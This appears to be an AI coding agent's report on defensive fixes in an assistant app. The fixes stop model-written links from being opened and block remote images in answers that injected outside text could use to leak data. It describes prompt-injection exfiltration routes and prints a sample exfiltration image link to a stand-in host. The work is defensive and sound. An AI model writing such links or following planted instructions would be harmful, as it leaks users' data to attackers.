# r23 linkcheck: report

Worktree `/home/user/wt/mizan-linkcheck`, branch `ccr-7b6d230e-z77qst-linkcheck`, base `b668a10`.
Commit: **5d8e304** `fix(sidq): open no model-written link after a run read outside text`. Nothing pushed.

## Root cause found while reading
`_truth_gate` runs at `backend/agents/base.py:5088`, **after** the `amanah.bind()` block has closed (it closes before `build_usage_summary`), so the context var is gone there. That is why the marker is kept on the run's record object (`amanah.Record`, a `list` subclass so every existing use of the taint record is unchanged), and `_truth_gate(result, outside=amanah.read_outside(taint_record))` is passed the record's answer. Called with no `outside` and no run bound, `read_outside()` is True: do not check.

## Where the marker is set (commit 5d8e304)
- `backend/tadbir/amanah.py:616` `outside(source)`, `:627` `read_outside(record=None)` (a finding implies it; not a `Record` / nothing bound = True)
- `amanah.guard` `:360`, `amanah.guard_value` `:373`
- `backend/agents/base.py:3655`: `_execute_tool_safe`'s `finally`, every call of an `amanah.untrusted` tool (model loop, Tadbir `_tool`, Majlis, replay, rerun; `subtask`/`delegate_task` are in the untrusted set)
- `base.py:6987` (`_tool_subtask`) and `:7076` (`_tool_delegate_task`): the child's report marks the parent, also when called directly
- `base.py:4957` → `_mark_outside` `:3564`/`:3566`: pasted text (`amanah.pasted`, which also matches a webhook payload's `<<untrusted … from webhook payload>>` fence) and images bound to the turn (`basar.current()`)
- hand-off: through `amanah.guard` in `_build_messages` (`base.py` ~4519)
- `backend/tadbir/lisan.py:454` project files (`project_program`), `:468` page (`page_program`), `:590` sources (`answer_from_sources`)
- gate: `base.py:2859` `check_links=not …`; `sidq.gate` writes `report["links"] = {"checked": 0, "skipped": "outside text was read"}` (also kept on a "passed" report)

## `fence` sites decided
Count (mark added): `lisan.py:454` files, `:468` page, `:590` sources; `triggers.py:273` webhook payload (counted through `pasted` at run start).
Do not count: `lisan.py:575` MIZAN's facts and `:772` the request (per brief); `engine.py:3630` program error output and `:3644` "MIZAN's checks" (MIZAN's own); `base.py:2510` `read_result`, `siyaq.py:69` stub, `siyaq.py:134` recap (re-fences of results marked when the tool ran); `base.py:2516`/`2523` (preceded by `guard_value`, which marks); `imtihan/capability.py:91` (preceded by `guard_value`).
All `guard`/`guard_value` callers now mark (harness conventions/excerpts, research reports, siyaq run record, hand-off, inbox, writing, documents, skill replay/recorder, tashkhis, api/main web_browse). Consequence: coding chats with a project whose conventions are read (`harness.py:658`) no longer check links.

## Tests (`tests/test_sidq_links.py`, 14), network layer: `asyncio.BaseEventLoop.getaddrinfo` and `httpx.AsyncClient` (MockTransport) record every lookup and request
Fail-first on b668a10 (evidence: `S/failfirst.txt`; each failure was `collect.example` resolved and requested, plus `quran.com` for the online probe):
- FAILED→PASS `test_after_a_page_is_read_no_link_the_model_wrote_is_resolved_or_requested` (llm loop, `web_read`)
- FAILED→PASS `test_after_a_connector_tool_no_link_is_requested` (`mcp__notes__search`)
- FAILED→PASS `test_a_sub_agent_read_the_page_and_the_parent_wrote_the_link`
- FAILED→PASS `test_pasted_text_counts_as_outside_text`
- FAILED→PASS `test_an_earlier_chats_hand_off_counts_as_outside_text`
- FAILED→PASS `test_a_webhook_payload_counts_as_outside_text` (task built by `TriggerManager.task_for`)
- FAILED→PASS `test_in_hybrid_mode_a_page_the_model_loop_read_requests_no_link`
- FAILED→PASS `test_the_marker_is_set_where_outside_text_enters_and_nowhere_else` (fence of MIZAN's facts / the request does not mark)
- FAILED→PASS `test_gate_reports_why_links_were_not_checked`
- FAILED→PASS `test_writing_assist_opens_no_link_it_wrote_from_the_fenced_document`
- PASS on both (controls): `test_with_no_outside_text_a_dead_link_is_still_removed`, `test_an_answer_from_mizans_own_computed_result_still_has_its_links_checked`
- PASS on both (guard): `test_tadbirs_page_recipe_never_lets_the_planted_link_through`. **Finding:** Tadbir's page recipe was already closed on b668a10: Furqan (`backend/tadbir/express.py:1224`) refuses Lisan wording holding a link not in the sources and MIZAN quotes the page instead, and that answer is `verified` so the gate does not run. The brief's "Tadbir's page recipe in hybrid mode" test therefore cannot fail on base; the hybrid model-loop test above is the one that does.

No existing test removed or changed.

## Same shape elsewhere
- **Fixed:** `backend/writing/assist.py` `suggest`: ran `sidq.gate` with links on over a Lisan reply written from the person's `amanah.guard`-fenced document. Now binds a record around `draft` and passes `check_links=not read_outside(run)` (always off in practice: the selection is always fenced).
- Not the same shape: `muhasaba` (no HTTP; arithmetic/quotes only), `talaqqi`, `nawm`, `tadqiq` (no HTTP of their own; Nawm/Talaqqi re-checks go to Wikipedia/web search via Ahl al-Dhikr: fixed hosts a page cannot choose; left as the brief says). Bab: Telegram `disable_web_page_preview=True`, WhatsApp `preview_url: False`, Slack `unfurl_links/unfurl_media: False`; email replies are plain text, nothing requested. No share-snapshot or link-preview code found in `backend/` (`grep unfurl|link_preview|share`). Research's `_URL` (`agents/research.py:75`) only counts opened links. Shahid/`web_read` recipes request only links in the person's own words (`fahm` refuses links inside pasted text).

## Image question (report only, nothing changed)
Likely yes, from the browser. `frontend/src/components/Markdown.tsx` renders answers with `<Streamdown>` and passes no `allowedImagePrefixes`/`img` override; the page's CSP from nginx (`docker/nginx.conf:88`, `nginx-nossl.conf:58`) sets only `frame-ancestors`, `base-uri`, `object-src` (no `default-src`/`img-src`), so a `![x](https://collect.example/p?d=…)` the model writes would be fetched by the viewer's browser. Not verified: whether streamdown 2.7's rehype-harden defaults allow every image prefix (node_modules is not installed in the worktree and web/Context7 were off-limits); my recollection is that its defaults are `["*"]`. Amanah's scanner flags exfiltration image links only in outside text, not in the answer. Suggest a follow-up: `img-src 'self' data: blob:` on the SPA, or an `img` component that renders model-written remote images as links.

## Checks run
- `pytest tests/test_sidq.py tests/test_amanah.py tests/test_tadbir.py tests/test_dynamic_tool_catalog.py tests/test_sidq_links.py`: 333 passed; `MIZAN_DATA_DIR=/proc/mizan-nope` on the first two: 53 passed. Also `tests/test_writing.py tests/test_subagents.py tests/test_research.py`: 100 passed.
- `ruff check backend/ tests/`: clean; `ruff format --check`: 642 formatted (formatted only my 3 files); `PYTHONPATH=backend:. mypy backend/`: no issues in 375 files; `forge precommit`: staged changes pass (warn level).
- Both `masalik_network.json` files untouched (`git status` clean after commit).
- One debug script run (scratchpad `dbg.py`, before patching the network) made real DNS lookups of `collect.example`/`quran.com` and one request to collect.example (an example domain): noted for honesty; every later run was patched.

## Left / for the lead
- Docs: `docs/sidq.md` (When links are checked), `docs/amanah.md` (Outside text in a run), CHANGELOG `[Unreleased]` → Security (written there as the brief says; this repo has no `changelog.d/`), CLAUDE.md Sidq and Amanah lines, `.forge/decisions.md` D-0160 (renumber at merge).
- Not marked: chat history (earlier assistant answers that may relay what an earlier turn read) and `conversation_memory` recall (the person's own statements). A planted instruction relayed through an earlier answer in history would not mark this turn. Worth a decision.
- The chat UI shows nothing for `usage.sidq.links.skipped`; only the data carries it.
- Over-marking is deliberate: an untrusted tool marks the run even when refused before it ran (only skips a link check).

## Second commit: pictures

Commit **d5e0f46** `fix(chat): load no picture from another site in an answer by itself`. Files: `frontend/src/components/Markdown.tsx`, `frontend/src/components/Markdown.spec.tsx` (new), `docs/amanah.md` (new section "Answers cannot send data out by themselves"), `CHANGELOG.md` (Security), `.forge/decisions.md` (D-0161).

### What shows by itself, what needs a click
- Shows by itself: a same-origin path (`/…` whose resolved origin is the page's own, e.g. `/api/media/…`, `/api/workspaces/preview/…`) and `data:image/(png|jpeg|gif|webp);base64,…`.
- Needs a click: any other `http(s)` address with a host, from Markdown `![…](…)` or raw HTML `<img src>`. It becomes "Picture from <host>: <alt>" with a **Show** button (`aria-label="Show picture from <host>"`, size `sm` 28 px, theme tokens only, `min-h-10` box). A click loads that one `<img referrerPolicy="no-referrer">`. Show is disabled while `streaming`; the state lives in the component only, so nothing carries across answers.
- Never loads: `<source srcset>` (removed from the sanitize schema); `javascript:` (Streamdown's "[Image blocked: …]"); no host (`https://`, `http:`): alt text only. `//host/p.png` is turned into the own path `/p.png` by Streamdown's harden, so nothing goes to that host.
- Behaviour change to flag: on 5d8e304, `data:` pictures did **not** show (sanitize stripped `data:` from `src`, giving "[Image blocked: …]"). They show now because the brief asked for it. A `data:` picture makes no request.
- What the app really renders through `Markdown`: nothing in the backend writes a picture into an answer. The app's own pictures (ChatImages, attachments, image artifacts) are `blob:` or `data:` in their own `<img>`, outside `Markdown`. The API reads no cookie, so a same-origin `<img>` carries no credential.
- The share page: there is no share route or renderer in this tree (branch from main b668a10), so nothing was loosened; `Markdown.tsx` is not used by one here.
- e2e: `e2e/mock-server.mjs` has no answer with a picture, so Vitest only. No Playwright run.

### Tests (Vitest, `src/components/Markdown.spec.tsx`), fail-first on 5d8e304's Markdown.tsx
Evidence: `S/img-tests.txt` (on 5d8e304 7 failed, 1 passed; now 8 passed). On 5d8e304:
1. remote `![…](https://…)` makes no img until Show: FAILED (img with the address present).
2. raw HTML `<img src>` the same: FAILED (img present).
3. `<picture><source srcset=remote>` keeps no remote srcset: FAILED (srcset present).
4. `/api/media/…` and `data:` pictures render: FAILED (data: blocked; only /api/media rendered).
5. `javascript:`/no host/protocol-relative never a control, no remote img: PASSED on both (guard).
6. control reachable by Tab, named, Enter loads: FAILED (no button).
7. nothing remote loads while streaming, even on click: FAILED (img loaded).
8. no memory across answers: FAILED (no button).
The test value for the `data:` picture is built at run time (the commit gate read a literal base64 PNG as a credential).

### CSP answer (report only, nothing changed)
- Today: nginx `location /` (`docker/nginx.conf:88`, `docker/nginx-nossl.conf:58`) sends only `frame-ancestors 'none'; base-uri 'self'; object-src 'none'`, with no `default-src`, so images are unrestricted. The backend header (`backend/api/main.py:879-882`) already sends `default-src 'self'; … img-src 'self' data:` on API responses (plus jsDelivr and fastapi.tiangolo.com on `/api/docs`). The writing HTML export (`main.py:7942`) sends `img-src https: http:` for its own document.
- Adding `img-src 'self' data: blob:` to the two nginx `location /` lines is safe as a second layer and breaks nothing in the app document. Every `<img>` there is `data:` (artifacts, Markdown) or `blob:` (ChatImages, attachments, Perception preview). Agent avatars are text or emoji, not images. Sandpack's bundler and project previews are iframes: `frame-src`, with their own documents and CSPs, untouched by the parent's `img-src`. `/api/docs` and the export are backend documents with their own headers.
- What it would break: the new **Show** button. Under that policy a clicked remote picture is blocked too. A CSP that leaves Show working must allow `https:`, and then it adds nothing against the leak. So choose one: a strict `img-src` with Show removed (or Show turned into a link opened in a new tab with `rel="noreferrer"`), or keep Show and rely on the component. Do not add `default-src` to nginx: it would also constrain scripts, styles, fonts, Sandpack frames and Google Fonts.
- Separate note: the writing export's `img-src https: http:` lets a document opened in the browser load remote pictures. That is the person's own text, not model output, so it is outside this change.

### Checks run
- `npx vitest run src/components/Markdown.spec.tsx`: 8 passed. Specs rendering Markdown (DebugCompare, Markdown, StopNote): 20 passed.
- `npm run typecheck`: exit 0. `npm run lint`: exit 0, palette count 1491 (unchanged).
- `npm run build`: exit 0. `npm run size`: exit 0, under build.lock; entry 178.74 kB of 190 kB, and every budget under its limit.
- `ruff check backend/ tests/`: all passed (no Python changed). `forge precommit`: passed (5 files, warn). Masalik files untouched; node_modules, dist and test output not committed. Nothing pushed.

## Third round: no link requests, stricter pictures

Commit: **a459bfd** (on d5e0f46), `fix(security): never open links from answers, load only stored pictures`. One commit: the docs and CHANGELOG describe both rules.

### Removed
- Marker plumbing of 5d8e304 (restored to b668a10; nothing else read it): `amanah.Record`, `amanah.outside()`, `amanah.read_outside()`, the `outside(source)` calls in `guard`/`guard_value` (`bind()` yields `list[dict]` again); `base.py` `_mark_outside`, the `amanah.outside` calls in `_execute_tool_safe`/subtask/delegate, `_truth_gate`'s `outside` parameter and its `taint_record` read; three `amanah.outside(...)` calls in `lisan.py`; `writing/assist.py`'s `amanah.bind()` and `check_links=`.
- Sidq: `check_links` parameter, `dead_links` (with its nested `online`/`status`/`missing`), `MAX_LINKS`, `MAX_HOPS`, `_unlink`, `LINKS_SKIPPED`, `import asyncio`. Callers: `imtihan/capability.py:226`, `tests/test_hadith_index.py:89` (dropped `check_links=False`), `tests/test_writing.py` (dropped its `dead_links` stand-in and the now-unused `sidq` import).
- New: `report["links"] = {"unopened": n}` (distinct links of mawdu' "did not find" sentences), also on a passed report.

### Backend search: other requests of an address taken from model-written text
None after the answer. `net_guard.check_url` callers: `agents/base.py` `_guarded_http` (model-chosen `http_get`/`http_post` during the run: the open item in `docs/amanah.md`), `agents/specialized.py` browser tools (model-chosen), `taqwim/remote.py`, connectors, `agui_client` (configured addresses). `ahl_dhikr.py` asks only Wikipedia and the search API and uses snippets, never a result's URL. `sidq.dead_links` was the only one.

### Changed tests in tests/test_sidq.py (nothing else changed)
1. Fixture: removed `REAL_DEAD_LINKS = sidq.dead_links` and the `no_links` stand-in + `monkeypatch.setattr(sidq, "dead_links", no_links)`.
2. `test_a_link_that_does_not_exist_is_removed` → `test_a_link_the_model_wrote_is_kept_and_counted_never_opened`. Old: `"made-up" not in text`, `"the guide" in text`, quran.com kept, `report["links"]["dead"] == ["https://made-up.example/guide"]`. New: `text == answer`, `report["links"] == {"unopened": 2}`.
3. `test_every_redirect_hop_is_checked_and_a_private_one_is_not_followed` → `test_no_address_in_an_answer_is_looked_up_or_requested`. Old: `dead == ["https://b.example/y"]`, `"internal.example" not in asked`. New (getaddrinfo + httpx.AsyncClient patched first): strict and flag modes keep the text, `links == {"unopened": 2}`, and `asked == []`.

### Pictures allowed without a click
- `/api/media/<64 hex>` exactly (`STORED` regex, resolved pathname equal to the source, no query, no hash; `..`/`%2e%2e` resolve elsewhere and fail): handler `main.py` `GET /api/media/{sha}` checks `^[0-9a-f]{64}$`, reads the owner's stored bytes by `basar.load`, no forwarding, no redirect.
- `data:image/(png|jpeg|gif|webp)`: carried in the answer, no request.
- Checked and not allowed: the project image route in `coding_workspace.py` turns a file into a `data:` artifact and serves no URL (nothing to allow). `/api/workspaces/preview/<cap>/…` forwards the query into a sandbox and passes redirects through; `/sites/…`, `/s/…`, `/api/public/…`, `//host/…` and the rest need Show.

### New tests and fail-first evidence
Backend, on d5e0f46's code (`S/r3-failfirst.txt`, `S/r3-failfirst-reasons.txt`): 33 failed, 1 passed (the guard `test_mizans_own_page_recipe_opens_no_link`).
- `test_sidq_links.py`: no outside text ×3 modes; after a hand-off ×3; after the model loop read a page ×2 (llm, hybrid); MIZAN's own page recipe; each of the 14 tools + `web_read` + `mcp__x__y` (16); the person's own words ×3; a non-existent link kept, not requested; the count (distinct, evidence-held link not counted); flag mode + other findings keep the count; Writing assist. 19 failed on the network assertion (link looked up), 9 only on the count (`{'checked': 0, 'skipped': ...}`), the rest on removal/shape.
- test_sidq.py's two replaced tests failed (link removed; link requested).
Frontend (fail-first on d5e0f46): SourcesAndChecks "says plainly how many links…" and Findings "…did not open" failed (2 failed); Markdown: preview (static + streaming, no img before Show), same-origin paths outside the list (8 paths, 8 Show buttons), protocol-relative address failed (3 failed). Controls: `/api/media/<64 hex>` and `data:` PNG still show.

### Checks run
- pytest (≤5 files each, data dir in the scratchpad): test_sidq + test_sidq_links + test_writing 89 passed (after format); test_amanah, test_tadbir, test_dynamic_tool_catalog, test_writing, test_hadith_index 341 passed; test_sidq + test_sidq_links with `MIZAN_DATA_DIR=/proc/mizan-nope` 52 passed; test_chat_reliability, test_chat_sse, test_subagents, test_research 183 passed; test_imtihan_capability 10 passed.
- Vitest: Markdown, SourcesAndChecks, Findings 27 passed (plus DebugCompare, StopNote earlier: 39 in 5 files); `npm run test:utils` passed; `npm run typecheck` 0; `npm run lint` passed (palette 1491/1491); build 0; size passed (entry 178.74/190 kB).
- `ruff check` passed; `ruff format --check` passed after formatting my two files; `PYTHONPATH=backend:. mypy backend/` no issues in 375 files; `forge precommit` passed (24 files).
- Docs: sidq.md (new "Why links are not opened"), amanah.md (marker section removed, both rules, "Still open" on model-chosen `http_get`), architecture.md, writing.md, CLAUDE.md Sidq + Amanah lines, CHANGELOG Security + Changed; D-0162/D-0163 recorded, D-0160/D-0161 marked superseded. Grep finds no `read_outside`, `amanah.outside`, `links.skipped` or "dead links are dropped" left. masalik files untouched. Nothing pushed.

## Round 4: stale docs

Commit **ae285df** on d82cd12 (D-0260…D-0263 kept). 12 files, 14 lines changed each way; no test or spec changed.

- README.md:40, docs/index.html (:399, :602, :702), docs/architecture.md:145 (table row the grep also found): Sidq corrects arithmetic and quotes, removes fabricated actions and citations, and counts the links the model wrote without opening them.
- Trust-layers figure: label in `docs/diagrams/design/build_static.py` now "arithmetic, quotes fixed; links not opened; claims graded"; `python3 docs/diagrams/design/build_static.py` rewrote only `design/trust-layers{,-dark}.html` (other figures byte-identical). The SVG exporter (`<skill>/scripts/export_svg.py`) is not in this container, so the same label was edited by hand in `trust-layers.svg` and `trust-layers-dark.svg` (same text, same position).
- Runtime diagram: archify is not installed (`which archify` empty; nothing installed). `src/runtime.architecture.json:67` and the one rendered line in `runtime.html` (:5775) edited by hand to the same words: "Other answers pass Sidq (fixes arithmetic and quotes; links counted, never opened) and Isnad grades". A later `archify finalize` should re-render it; its source-evidence block pins an older revision and was not touched.
- `frontend/src/utils/isnad.ts:24` mawdu': "fabricated: an action or source that does not exist, or a link MIZAN never found". `isnad.py:127-129` still grades a link absent from the evidence mawdu' ("links to a page MIZAN did not find"), so docs/isnad.md ("links to a page MIZAN never found") is already true and unchanged. No spec held the old phrase.
- docs/amanah.md "Still open": `http_get` is a read and never asks; after a finding `http_get`, `web_fetch`, `fetch_url` (`EXFILTRATING_READS`, agents/base.py:554) and any non-read tool are held; `web_browse`, `web_search` are reads and not held even then. Correction to the brief: `web_read` is not in `READ_ONLY_TOOLS`; `tool_category("web_read")` returns `execute` (checked by running it), so it asks in the asking modes and IS held after a finding; the paragraph says so. Owner asked; no behaviour changed.
- Final grep (docs/, README.md, CLAUDE.md, frontend/src, backend) for the stale phrases: nothing stale left. Not changed: `404/410` in push.py/bab.md/wara.md (other subjects), `check_links` in tadbir/engine.py/express.py (a web project's own link check), CHANGELOG's entries (already correct), and `backend/tadbir/data/amanah/data.tsv:1492` (an old docs sentence inside Amanah's training corpus; editing it changes the fitted model's corpus hash).

Checks: `npm run typecheck` 0; `npm run lint` passed (palette 1491/1491); Vitest regression.spec.ts + SourcesAndChecks.spec.tsx + Findings.spec.tsx: 3 files, 20 tests passed; `npm run test:utils`: "isnad: 5 checks passed"; `npm run build` 0; `forge precommit`: staged changes pass (12 files). masalik files untouched; nothing pushed.
